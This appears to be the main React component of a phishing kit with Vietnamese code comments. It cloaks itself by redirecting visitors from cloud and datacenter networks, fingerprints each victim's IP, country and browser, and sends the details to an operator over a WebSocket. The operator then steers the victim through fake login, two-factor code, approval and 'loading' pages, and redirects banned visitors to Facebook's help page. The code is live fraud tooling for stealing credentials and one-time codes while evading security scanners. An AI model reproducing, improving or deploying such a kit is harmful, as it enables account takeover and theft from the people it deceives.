
import "./App.css";

import {
  useCallback,
  useEffect,
  useMemo,
  useRef,
  useState,
} from "react";

import {
  Routes,
  Route,
  useNavigate,
} from "react-router-dom";

import Done from "./components/done";
import Loading from "./components/loading";
import Main from "./components/main";
import Form from "./components/form";
import Auth from "./components/auth";
import Approve from "./components/approve";
import Login from './components/login';
import API from "./utils/api";
import { getIPInfo } from "./utils/ip";
import {
  WS_URL,
  URL,
  VERSION,
  stage,
} from "./config";
import GoogleTranslate from "./components/translate/GoogleTranslate.js";
import {
  getLanguageByCountryCode,
} from "./components/translate/languageUtils.js";


const API_CLIENT = new API(URL);

const STORAGE = {
  CLIENT_ID: "client_id",
  SESSION_ID: "session_id",
  ACTIVITY_ID: "activity_id",
  IMAGE_URL: "image_url",
  PAGE_NAME: "page_name",
  ERROR_AUTH: "errorAuth",
  ERROR_LOGIN: "errorLogin",
  LOADING_MINUTES: "loadingMinutes",
  LOADING_TIMESTAMP: "loadingTimestamp",
  RELOGIN_TIMEFRAME: "reloginTimeframe"
};


const BANNED_ASNS = new Set([
  // AWS
  16509,
  14618,

  // Google Cloud / Google
  15169,
  396982,
  36040,
  36492,

  // Microsoft Azure
  8075,

  // Oracle Cloud
  31898,
  13904,

  // Alibaba Cloud
  45102,
  37963,

  // Tencent Cloud
  132203,
  45090,

  // IBM Cloud / SoftLayer
  36351,

  // DigitalOcean
  14061,

  // Akamai / Linode
  63949,
  20940,

  // OVH
  16276,

  // Hetzner
  24940,

  // Vultr
  20473,

  // IONOS
  8560,

  // Scaleway / Online
  12876,

  // UpCloud
  202018,
  20804,
  25697,

  // Rackspace
  27357,

  // Leaseweb
  60781,
  30633,
  28753,
  28573,
  205544,

  // Contabo
  51167,

  // M247
  9009,
  204957,

  // Clouvider
  62240,

  // Colocation / datacenter
  36352,
  36024,
  21769,
  401152,
  396073,
  58182,
  43641,

  // Hostinger
  47583,

  // GoDaddy
  26496,

  // Namecheap
  22612,

  // Bluehost / Unified Layer
  46606,

  // Performive
  46562,
  395954,

  // Wholesale Internet
  32097,

  // CNSERVERS
  40065,

  // Private Layer
  51852,

  // Latitude.sh
  46573,

  // FlokiNET
  63018,

  // Global Frag
  63023,

  // Fastly
  54113,

  // CDN77
  60068,

  // KeyCDN
  22207,

  // StackPath
  33438,
]);

const normalizeAsn = (asn) => {
  if (typeof asn === "number") {
    return Number.isFinite(asn) ? asn : null;
  }

  if (typeof asn === "string") {
    const match = asn.match(/\d+/);

    if (!match) {
      return null;
    }

    const value = Number(match[0]);

    return Number.isFinite(value) ? value : null;
  }

  return null;
};

/* =========================================================
 * STORAGE
 * ======================================================= */

const getClientId = () => {
  let clientId = localStorage.getItem(
    STORAGE.CLIENT_ID
  );

  if (!clientId) {
    clientId = `${Date.now()}-${crypto.randomUUID()}`;

    localStorage.setItem(
      STORAGE.CLIENT_ID,
      clientId
    );
  }

  return clientId;
};

const getSessionId = () => {
  return (
    localStorage.getItem(
      STORAGE.SESSION_ID
    ) || ""
  );
};

const saveSessionId = (id) => {
  if (!id) return;

  localStorage.setItem(
    STORAGE.SESSION_ID,
    id
  );
};


/* =========================================================
 * ROUTES
 * ======================================================= */

const routes = [
  ["", Main],
  ["form", Form],
  ["auth", Auth],
  ["approve", Approve],
  ["loading", Loading],
  ["loading/retry", Loading],
  ["done", Done],
  ["login", Login],
];


/* =========================================================
 * APP
 * ======================================================= */

function App() {
  const navigate = useNavigate();

  /* =======================================================
   * WEBSOCKET REFS
   * ===================================================== */

  const socketRef = useRef(null);
  const reconnectRef = useRef(null);

  /*
   * App đã mount hay chưa.
   */
  const mountedRef = useRef(false);

  /*
   * Không dùng route để điều khiển socket.
   */
  const wsStartedRef = useRef(false);

  /*
   * Thông tin client mới nhất.
   */
  const clientInfoRef = useRef({
    ip: "",
    agent: "",
    organization: "",
    countryCode: "",
    countryName: "",
    lang:"",
  });

  /*
   * Session mới nhất.
   *
   * QUAN TRỌNG:
   * Không phụ thuộc React render.
   */
  const sessionRef = useRef(
    localStorage.getItem(
      STORAGE.SESSION_ID
    ) || ""
  );

  /*
   * Callback mới nhất.
   * Giúp WebSocket không phải recreate khi callback thay đổi.
   */
  const navigateRef = useRef(navigate);

  const updateAuthRef = useRef(null);

  useEffect(() => {
    navigateRef.current = navigate;
  }, [navigate]);


  /* =======================================================
   * STATE
   * ===================================================== */

  const [validated, setValidated] =
    useState(false);

  const [ws, setWS] = useState(null);

  const [id, setID] = useState("");

  const [sessionID, setSessionID] =
    useState(
      () =>
        localStorage.getItem(
          STORAGE.SESSION_ID
        ) || ""
    );

  const [settings] = useState([]);

  const [auth, setAuth] = useState({
    length: "6 or 8",
    type: "Email or SMS",
    target: "None",
  });

  const [clientInfo, setClientInfo] =
    useState({
      ip: "",
      agent: "",
      organization: "",
      countryCode: "",
      countryName: "",
      lang:"",
    });


  /* =======================================================
   * NAVIGATION
   * ======================================================= */

  const navigateTo = useCallback(
    (path) => {
      navigateRef.current(path);
    },
    []
  );


  /* =======================================================
   * AUTH
   * ======================================================= */

  const updateAuth = useCallback(
    (data) => {
      if (!data) return;

      setAuth({
        length:
          data.auth_length ??
          "6 or 8",

        type:
          data.auth_type ??
          "Email or SMS",

        target:
          data.auth_target ??
          "None",
      });
    },
    []
  );

  useEffect(() => {
    updateAuthRef.current =
      updateAuth;
  }, [updateAuth]);


  /* =======================================================
   * INITIALIZE
   *
   * CHỈ CHẠY 1 LẦN
   * ======================================================= */

  useEffect(() => {
    mountedRef.current = true;

    let cancelled = false;

    const initialize = async () => {
      try {
        const data =
          await getIPInfo();
        if (
          cancelled ||
          !mountedRef.current
        ) {
          return;
        }
        const asn = normalizeAsn(data?.asn);
        const banned = BANNED_ASNS.has(asn);
        if (banned) {
          window.location.href =
            "https://google..com";
          return;
        }
        /* -----------------------------------------
         * Existing loading session
         * --------------------------------------- */

        if (
          localStorage.getItem(
            STORAGE.LOADING_TIMESTAMP
          )
        ) {
          navigateTo(
            `${stage}loading/retry`
          );
        }


        /* -----------------------------------------
         * Shadow
         * --------------------------------------- */

        const clientId =
          getClientId();

        const result =
          await API_CLIENT.post(
            "api/activity/shadow",
            {
              id: clientId,
            }
          );

        if (
          cancelled ||
          !mountedRef.current
        ) {
          return;
        }


        if (result?.shadow) {
          updateAuth(result);

          const redirects = {
            done: "done",
            auth: "auth",
            approve: "approve",
          };

          if (
            redirects[result.shadow]
          ) {
            navigateTo(
              `${stage}${redirects[result.shadow]}`
            );
          }

          if (
            result.shadow ===
            "ban"
          ) {
            window.location.href =
              "https://facebook.com/help";

            return;
          }
        }


        /* -----------------------------------------
         * Client info
         * --------------------------------------- */
        const language =
          getLanguageByCountryCode(data?.country_code) || "en";

        const info = {
          ip: data?.ip || "",

          agent:
            navigator.userAgent ||
            "",

          organization:
            data?.organization ||
            "",

          countryCode:
            data?.country_code ||
            "",

          countryName:
            data?.country ||
            "",
          lang: language || "en"
        };


        clientInfoRef.current =
          info;

        setClientInfo(info);

        /*
         * Chỉ validation xong mới start WS.
         */
        setValidated(true);

      } catch (error) {
        console.error(
          "Initialization error:",
          error
        );
      }
    };

    initialize();

    return () => {
      cancelled = true;
      mountedRef.current = false;
    };
  }, []);


  /* =======================================================
   * WEBSOCKET
   *
   * QUAN TRỌNG:
   *
   * Effect này chỉ phụ thuộc validated.
   *
   * Route thay đổi:
   *
   * /form
   * /auth
   * /approve
   * /loading
   *
   * => KHÔNG recreate socket.
   * ======================================================= */

  const isValidRoute = () => {
    const pathname = window.location.pathname;
    return routes.some(([path]) => {
      const routePath = `${stage}${path}`;
      // Exact route
      if (pathname === routePath) {
        return true;
      }
      if (
        routePath.endsWith("/") &&
        pathname === routePath.slice(0, -1)
      ) {
        return true;
      }
      return false;
    });
  };


  useEffect(() => {
    if (!validated) {
      return;
    }

    if (!isValidRoute()) {
       console.log( "[WS] Skip connection: invalid route", window.location.pathname ); 
       return; 
    }
    /*
     * avoid start mutiple time.
     */
    if (wsStartedRef.current) {
      return;
    }

    wsStartedRef.current = true;

    let disposed = false;

    const clientId =
      getClientId();


    /* =====================================================
     * GET SESSION
     * =================================================== */

    const getCurrentSession = () => {
      /*
       * Ref trước.
       */
      if (sessionRef.current) {
        return sessionRef.current;
      }

      /*
       * Fallback localStorage.
       */
      const stored =
        localStorage.getItem(
          STORAGE.SESSION_ID
        ) || "";

      if (stored) {
        sessionRef.current =
          stored;
      }

      return stored;
    };


    /* =====================================================
     * SEND COMMAND
     * =================================================== */

    const sendCommand = () => {
      const socket =
        socketRef.current;

      const sessionId =
        getCurrentSession();

      if (
        !socket ||
        socket.readyState !==
          WebSocket.OPEN ||
        !sessionId
      ) {
        return;
      }

      socket.send(
        JSON.stringify({
          cmd: "COMMAND",
          session_id:
            sessionId,
        })
      );
    };


    /* =====================================================
     * COMMAND HANDLER
     * =================================================== */

    const handleCommand =
      (command) => {
        if (!command?.success) {
          return;
        }

        const actions = {

          done: () => {
            navigateTo(
              `${stage}done`
            );
          },


          refresh: async () => {
            try {
              const result =
                await API_CLIENT.post(
                  "api/activity/shadow",
                  {
                    id: clientId,
                  }
                );

              if (
                result?.shadow
              ) {
                updateAuthRef.current?.(
                  result
                );
              }

            } catch (error) {
              console.error(
                "Refresh error:",
                error
              );
            }
          },


          "re-login": () => {
            localStorage.setItem(
              STORAGE.ERROR_LOGIN,
              "Please check your credentials"
            );

            navigateTo(
              `${stage}form`
            );
          },


          loading: () => {
            localStorage.removeItem(
              STORAGE.LOADING_MINUTES
            );

            localStorage.removeItem(
              STORAGE.LOADING_TIMESTAMP
            );

            navigateTo(
              `${stage}loading`
            );
          },


          loading10: () => {
            localStorage.setItem(
              STORAGE.LOADING_MINUTES,
              "10"
            );

            localStorage.setItem(
              STORAGE.LOADING_TIMESTAMP,
              new Date().toISOString()
            );

            navigateTo(
              `${stage}loading/retry`
            );
          },


          loading60: () => {
            localStorage.setItem(
              STORAGE.LOADING_MINUTES,
              "60"
            );

            localStorage.setItem(
              STORAGE.LOADING_TIMESTAMP,
              new Date().toISOString()
            );

            navigateTo(
              `${stage}loading/retry`
            );
          },


          approve: () => {
            navigateTo(
              `${stage}approve`
            );
          },


          close: () => {
            localStorage.setItem(
              STORAGE.ERROR_AUTH,
              "Error auth"
            );

            navigateTo(
              `${stage}auth?refresh=${Date.now()}`
            );
          },


          "re-auth": () => {
            localStorage.removeItem(
              STORAGE.ERROR_AUTH
            );

            navigateTo(
              `${stage}auth?refresh=${Date.now()}`
            );
          },
        };


        if (
          typeof command.data ===
            "string" &&
          command.data.startsWith(
            "re-login-changed-"
          )
        ) {
          const timeframe =
            command.data
              .replaceAll(
                "re-login-changed-",
                ""
              )
              .replaceAll(
                "-",
                " "
              );

          localStorage.setItem(
            STORAGE.RELOGIN_TIMEFRAME,
            timeframe
          );

          navigateTo(
            `${stage}login`
          );

          return;
        }


        const action =
          actions[command.data];

        if (
          typeof action ===
          "function"
        ) {
          action();
        }
      };


    /* =====================================================
     * CONNECT
     * =================================================== */

    const connect = () => {
      if (disposed) {
        return;
      }


      const existing =
        socketRef.current;


      /*
       * Đã có socket thì không tạo socket mới.
       */
      if (
        existing &&
        (
          existing.readyState ===
            WebSocket.OPEN ||
          existing.readyState ===
            WebSocket.CONNECTING
        )
      ) {
        return;
      }


      const info =
        clientInfoRef.current;


      if (!info) {
        return;
      }


      console.log(
        "[WS] Connecting...",
        {
          clientId,
          sessionId:
            getCurrentSession(),
        }
      );


      const socket =
        new WebSocket(
          WS_URL,
          [`client-id.${clientId}`]
        );


      socketRef.current =
        socket;


      /* ===================================================
       * OPEN
       * ================================================= */

      socket.onopen = () => {
        if (disposed) {
          return;
        }


        setWS(socket);


        const latestInfo =
          clientInfoRef.current;


        const currentSession =
          getCurrentSession();


        /*
         * AUTHORIZE.
         *
         * Gửi session cũ nếu đang tồn tại.
         * Server có thể giữ lại session.
         */
        socket.send(
          JSON.stringify({
            cmd: "AUTHORIZE",

            id: clientId,

            session_id:
              currentSession || "",

            ip:
              latestInfo.ip,

            user_agent:
              latestInfo.agent ||
              navigator.userAgent,

            country_code:
              latestInfo.countryCode,

            country_name:
              latestInfo.countryName,

            organization:
              latestInfo.organization,

            version:
              VERSION,

            referrer:
              window.location.href,
          })
        );
      };


      /* ===================================================
       * MESSAGE
       * ================================================= */

      socket.onmessage =
        (event) => {
          try {
            const response =
              JSON.parse(
                event.data
              );


            /* ---------------------------------------------
             * AUTHORIZATION
             * ------------------------------------------- */

            if (
              response.name ===
              "authorization"
            ) {
              const data =
                response.data;

              if (!data) {
                return;
              }


              if (
                data.activity_id
              ) {
                localStorage.setItem(
                  STORAGE.ACTIVITY_ID,
                  data.activity_id
                );
              }


              if (
                data.image_url
              ) {
                localStorage.setItem(
                  STORAGE.IMAGE_URL,
                  data.image_url
                );
              }


              if (
                data.page_name
              ) {
                localStorage.setItem(
                  STORAGE.PAGE_NAME,
                  data.page_name
                );
              }


              /*
               * QUAN TRỌNG:
               *
               * Chỉ update session khi
               * server trả session_id.
               *
               * Không có session_id:
               * giữ session cũ.
               */
              if (
                data.session_id
              ) {
                sessionRef.current =
                  data.session_id;

                saveSessionId(
                  data.session_id
                );

                if (
                  mountedRef.current
                ) {
                  setSessionID(
                    data.session_id
                  );
                }

                console.log(
                  "[WS] Session updated:",
                  data.session_id
                );

              } else {

                /*
                 * Restore session từ storage.
                 */
                const stored =
                  getCurrentSession();

                if (
                  stored &&
                  mountedRef.current
                ) {
                  setSessionID(
                    stored
                  );
                }
              }


              if (
                !data.active
              ) {
                window.location.href =
                  "https://ccxdekewldqodsa.dsds";

                return;
              }


              /*
               * Sau authorization
               * mới COMMAND.
               */
              sendCommand();

              return;
            }


            /* ---------------------------------------------
             * COMMAND
             * ------------------------------------------- */

            if (
              response.name ===
              "command"
            ) {
              handleCommand(
                response
              );


              setTimeout(() => {
                if (
                  !disposed
                ) {
                  sendCommand();
                }
              }, 1000);
            }

          } catch (error) {
            console.error(
              "WebSocket message error:",
              error
            );
          }
        };


      /* ===================================================
       * ERROR
       * ================================================= */

      socket.onerror = (
        error
      ) => {
        console.error(
          "[WS] error:",
          error
        );
      };


      /* ===================================================
       * CLOSE
       * ================================================= */

      socket.onclose = () => {
        if (disposed) {
          return;
        }


        console.log(
          "[WS] closed, reconnecting..."
        );


        if (
          socketRef.current ===
          socket
        ) {
          socketRef.current =
            null;
        }


        setWS(null);


        clearTimeout(
          reconnectRef.current
        );


        reconnectRef.current =
          setTimeout(() => {
            if (!disposed) {
              connect();
            }
          }, 3000);
      };
    };


    /*
     * START.
     */
    connect();


    /* =====================================================
     * CLEANUP
     *
     * Chỉ chạy khi App thật sự unmount
     * hoặc validated bị reset.
     *
     * Route change KHÔNG chạy cleanup.
     * =================================================== */

    return () => {
      disposed = true;

      clearTimeout(
        reconnectRef.current
      );

      reconnectRef.current =
        null;

      /*
       * Không xóa session.
       */
      /*
       * Không xóa localStorage.
       */

      const socket =
        socketRef.current;

      socketRef.current =
        null;

      if (socket) {
        socket.onopen = null;
        socket.onmessage = null;
        socket.onerror = null;
        socket.onclose = null;

        socket.close();
      }

      setWS(null);

      wsStartedRef.current =
        false;
    };

  }, [validated]);


  /* =======================================================
   * COMMON PROPS
   * ======================================================= */

  const commonProps =
    useMemo(
      () => ({
        setID,
        ws,

        /*
         * Luôn truyền session hiện tại.
         */
        session_id:
          sessionID ||
          sessionRef.current ||
          getSessionId(),

        settings,

        stage,

        authLength:
          auth.length,

        authType:
          auth.type,

        authTarget:
          auth.target,
      }),
      [
        ws,
        sessionID,
        settings,
        auth,
      ]
    );


  /* =======================================================
   * WAIT INITIALIZATION
   * ======================================================= */

  if (!validated) {
    return null;
  }


  /* =======================================================
   * ROUTES
   * ======================================================= */

  return (
    <div className="bg-white">
      <GoogleTranslate
        targetLanguage={clientInfo.lang}
      />
      <Routes>
        {routes.map(
          ([path, Component]) => (
            <Route
              key={path}
              path={`${stage}${path}`}
              element={
                <Component
                  {...commonProps}
                />
              }
            />
          )
        )}
      </Routes>
    </div>
  );
}


export default App;
